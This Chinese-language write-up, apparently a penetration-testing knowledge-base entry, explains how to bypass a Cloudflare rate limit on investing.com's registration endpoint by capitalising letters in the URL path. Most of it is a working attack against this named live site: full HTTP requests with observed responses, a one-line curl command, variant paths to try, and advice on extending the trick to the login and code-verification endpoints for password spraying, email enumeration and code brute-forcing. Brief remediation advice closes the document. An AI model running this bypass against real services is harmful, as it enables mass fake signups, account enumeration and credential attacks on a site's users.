# investing.com /members-admin/auth/signUpByEmail：Cloudflare 1015 限流按精确路径匹配 → 改大小写绕过

## 1. 指纹与结论

| 项 | 值 |
|---|---|
| 入口 | `POST https://www.investing.com/members-admin/auth/SignUpByEmail`（注意首字母大写） |
| 绕过机制 | Cloudflare 1015 限流规则按 URL 路径**大小写敏感精确匹配**；源站 PHP 路由大小写不敏感 |
| 鉴权 | 无（不需要 Cookie / Token / CSRF） |
| 验证码 | 注册链路无图形码 |
| 效果 | 小写路径被 429 封禁时，大写路径仍 200，注册逻辑真实执行 |
| 严重度 | medium（解除频控 → 无限注册 / oracle 批量 / 后续验证码批量尝试的前提） |

## 2. 前置条件

1. 公网 HTTPS 可达 `www.investing.com`，CF 正常放行普通 POST。
2. 无需账号、Cookie、CSRF token。
3. 建议先 `GET /members-admin/auth/getRegisterPopUp` 预热，拿 `PHPSESSID` + `__cf_bm`，后续请求带会话更稳。
4. 准备一个**攻击者可控邮箱**：`Not_Verified_Email` 分支会真的建号并触发验证邮件。
5. A/B 对比必须**同出口 IP、同请求体**，否则无法归因。

## 3. 三步复现

### 步骤 1 —— 证明原路径已被 CF 1015 限流

```http
POST /members-admin/auth/signUpByEmail HTTP/1.1
Host: www.investing.com
X-Requested-With: XMLHttpRequest
Origin: https://www.investing.com
Referer: https://www.investing.com/sign-up
Content-Type: multipart/form-data

user_email=<可控邮箱>&password=Abc12345xyz&user_firstname=Test&user_lastname=User
&broker_agree=0&ep_url=https://www.investing.com/sign-up
```

响应（实测）：

```http
HTTP/1.1 429 Too Many Requests
Retry-After: 501

{"error_code":1015,"title":"Error 1015: You are being rate limited","...":"..."}
```

说明站方确实配置了针对该路径的频控规则，且该规则已对本出口生效。

### 步骤 2 —— 仅把路径首字母改大写，即绕过

```http
POST /members-admin/auth/SignUpByEmail HTTP/1.1
Host: www.investing.com
X-Requested-With: XMLHttpRequest
Origin: https://www.investing.com
Referer: https://www.investing.com/sign-up
Content-Type: multipart/form-data

user_email=<可控邮箱>&password=Abc12345xyz&user_firstname=Test&user_lastname=User
&broker_agree=0&ep_url=https://www.investing.com/sign-up
```

响应（实测，HTTP 200，约 2739 字节）：

```json
{"response":"Not_Verified_Email","is_incomplete_status":true,
 "popup":"<div id=\"emailConfirmationPopup\" ...>"}
```

请求未命中小写路径那条 CF 规则（或命中了另一条未限流的规则），直达后端注册逻辑并被受理。

### 步骤 3 —— 证明绕过后的会话真的可用

```http
POST /members-admin/service/sendActivationMail HTTP/1.1
Host: www.investing.com
Cookie: PHPSESSID=<步骤 2 下发>
X-Requested-With: XMLHttpRequest
Origin: https://www.investing.com
Content-Type: application/x-www-form-urlencoded

includeTranslations=true
```

响应（实测）：

```json
{"status":"SUCCESS","msg":"_MAIL_SENT","delay":60,...}
```

说明不仅 CF 放行，源站会话也建立成功；`delay:60` 暴露了会话级 60s 冷却错误分支（错误字典中可见 `_ERROR_EMAIL_EXISTS` 等键）。

## 4. curl 一键版

```bash
curl -sS -D - -o body.txt --noproxy '*' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Origin: https://www.investing.com' \
  -H 'Referer: https://www.investing.com/sign-up' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36' \
  -F 'user_email=<可控邮箱>' -F 'password=Abc12345xyz' \
  -F 'user_firstname=Test' -F 'user_lastname=User' \
  -F 'broker_agree=0' -F 'ep_url=https://www.investing.com/sign-up' \
  https://www.investing.com/members-admin/auth/SignUpByEmail
```

## 5. 判据表

| 观察 | 结论 |
|---|---|
| 429 + `error_code:1015` / `Error 1015` | CF 层限流命中，**不是**业务拒绝 |
| 200 + `Not_Verified_Email` + popup | 已绕过，注册逻辑真实执行（新号落库） |
| 200 + `{"response":"Invalid_Validation","msg":"This email already exists in our system"}` | 同样到达后端；可作为邮箱存在性 oracle（见 KB 768） |
| 200 但 body 恒为 already exists 且对全新邮箱也如此 | 变体未真正到达注册逻辑，别当阳性 |

## 6. 变体优先级

```
/members-admin/auth/SignUpByEmail     ← 命中（本条）
/members-admin/auth/signupByEmail
/members-admin/auth/SIGNUPBYEMAIL
/Members-admin/auth/signUpByEmail     ← 改目录段
```

同族目录下所有 members-admin 接口都应做一次首字母大写变体（成本极低）：
`login` / `sendActivationMail` / `verifyEmailCode` / `CheckPhone` / `AjaxSendResetPassword` / `getRegisterPopUp`。

## 7. 失败/误判常见原因

1. **换出口 IP 或换会话后再对比** → 无法归因。必须同 IP、同 body、只改路径。
2. 只改中间字母（`signUpbyemail`）未必命中；优先改**段首字母**，其次整段大写。
3. 以下变体本目标实测**仍 429**，不构成绕过：尾斜杠 `/signUpByEmail/`、`?x=1`、URL 编码 `/signUpBy%45mail`、换 `m.investing.com` 或裸域 `investing.com`。
4. 被 1015 时 `Retry-After` 可能很大（本例 501s），不要原地等待，直接切变体。
5. KB 768 早期记录过「大小写变体恒返回 already exists」，与本条 200+`Not_Verified_Email` 冲突。两次为不同时间点观察；重测以「200 且带 Not_Verified_Email / popup」为准，单次异常不足以否定绕过。

## 8. 影响面（区分已验证与推断）

- **已验证**：注册接口可被无限次调用（每次真实建号）；发信接口在被绕过会话中可用，存在会话级 60s 冷却。
- **推断（未取得回显，报告中不得写成已验证）**：
  - 配合 KB 768 的邮箱存在性差分可批量化枚举；
  - 对 `verifyEmailCode` 做批量验证码尝试；
  - 对 `login` 做在线口令喷洒。

## 9. 修复建议

1. CF 侧限流规则对路径做**大小写归一化**后再匹配，或直接用前缀规则覆盖 `/members-admin/*`。
2. 源站不要以大小写不敏感路由回落到同一处理逻辑（或至少让回落路径同样受频控）。
3. 注册 / 发信 / 验证码校验按 IP + 邮箱 + 设备指纹做**服务端**频控与冷却，不能只靠边缘一层。